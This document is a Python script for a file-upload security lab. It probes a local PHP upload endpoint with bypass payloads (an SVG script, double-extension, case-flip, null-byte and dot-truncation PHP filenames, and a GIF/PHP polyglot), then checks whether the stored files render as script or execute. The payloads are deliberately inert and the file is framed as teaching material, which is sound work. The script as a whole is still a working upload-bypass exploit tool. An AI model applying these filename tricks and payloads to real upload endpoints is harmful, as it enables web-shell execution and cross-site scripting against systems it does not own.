#!/usr/bin/env python3
# LAB-ONLY. Aim this at the upload lab in v5-lab/file-upload-attack-surface-lab.yml
# or any application YOU OWN. Never point it at a system you do not control.
#
# What it proves: extension validation and serving disposition are two different
# trust handoffs. A file the upload layer "rejects" by extension can still land
# on disk, and it is the serving route (Content-Type + Content-Disposition) that
# decides whether the stored bytes execute -- not the upload check.
#
# Expected output shape:
#   marker: a1b2c3d4
#   PROBE        UPLOAD                 SERVED-AS                    VERDICT
#   plain-svg    HTTP 200               text/html disp=none          XSS-RENDER
#   double-ext   HTTP 200               text/html disp=none          EXEC
#   null-byte    HTTP 200               rejected...                  REJECTED
# Every payload is inert: the "shell" echoes a marker string, the SVG only logs.

import http.client
import sys
import uuid

HOST, PORT = "127.0.0.1", 8081
MARKER = uuid.uuid4().hex[:8]


# Probes ordered quietest first. Each carries the marker so any later evidence
# in the lab (or a real engagement) is attributable to this run and deletable.
def build_probes():
    svg = ('<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg">'
           "<script>console.log('%s')</script></svg>" % MARKER)
    shell = "<?php echo 'EXEC-%s'; ?>" % MARKER
    poly = "GIF89a" + "\x00" * 30 + shell  # valid magic bytes, PHP after them
    return [
        ("plain-svg", "note-%s.svg" % MARKER, "image/svg+xml", svg),
        ("double-ext", "photo-%s.php.jpg" % MARKER, "image/jpeg", shell),
        ("case-flip", "photo-%s.pHP" % MARKER, "image/jpeg", shell),
        ("null-byte", "photo-%s.php\x00.jpg" % MARKER, "image/jpeg", shell),
        ("polyglot", "cat-%s.gif" % MARKER, "image/gif", poly),
        ("dot-trunc", "photo-%s.php." % MARKER, "image/jpeg", shell),
    ]


# Hand-rolled multipart: urllib cannot do file bodies, requests would add a
# dependency. Keeping it stdlib means the script runs on any analyst laptop.
def multipart(field, filename, ctype, body):
    b = "----lab" + uuid.uuid4().hex
    head = ("--%s\r\nContent-Disposition: form-data; name=\"%s\"; "
            "filename=\"%s\"\r\nContent-Type: %s\r\n\r\n"
            % (b, field, filename, ctype))
    data = head.encode() + (body.encode() if isinstance(body, str) else body) \
        + ("\r\n--%s--\r\n" % b).encode()
    return data, "multipart/form-data; boundary=%s" % b


def upload(filename, ctype, body):
    data, ctm = multipart("file", filename, ctype, body)
    c = http.client.HTTPConnection(HOST, PORT, timeout=10)
    c.request("POST", "/upload.php", data, {"Content-Type": ctm})
    r = c.getresponse()
    text = r.read().decode("utf-8", "replace")
    c.close()
    return r.status, text


def fetch(path):
    c = http.client.HTTPConnection(HOST, PORT, timeout=10)
    c.request("GET", path)
    r = c.getresponse()
    hdrs = dict(r.getheaders())
    text = r.read(4096).decode("utf-8", "replace")
    c.close()
    return r.status, hdrs, text


# SNIPPET-START
def main():
    print("marker: %s" % MARKER)
    print("%-12s %-18s %-34s %s" % ("PROBE", "UPLOAD", "SERVED-AS", "VERDICT"))
    for name, fname, ctype, body in build_probes():
        status, text = upload(fname, ctype, body)
        up = "HTTP %d" % status
        # The lab echoes the stored path; on real targets fall back to guessing.
        path = next((t for t in text.split() if t.startswith("/uploads/")), None)
        verdict = "REJECTED"
        detail = "no path returned"
        if path:
            st, hdrs, body2 = fetch(path)
            ct = hdrs.get("Content-Type", "?")
            disp = hdrs.get("Content-Disposition", "none")
            detail = "%s disp=%s" % (ct, disp[:10])
            if "text/html" in ct and MARKER in body2:
                verdict = "XSS-RENDER"
            elif "EXEC-" in body2:
                verdict = "EXEC"
            elif st == 200:
                verdict = "STORED-ONLY"
        print("%-12s %-18s %-34s %s" % (name, up, detail, verdict))
# SNIPPET-END


if __name__ == "__main__":
    sys.exit(main())
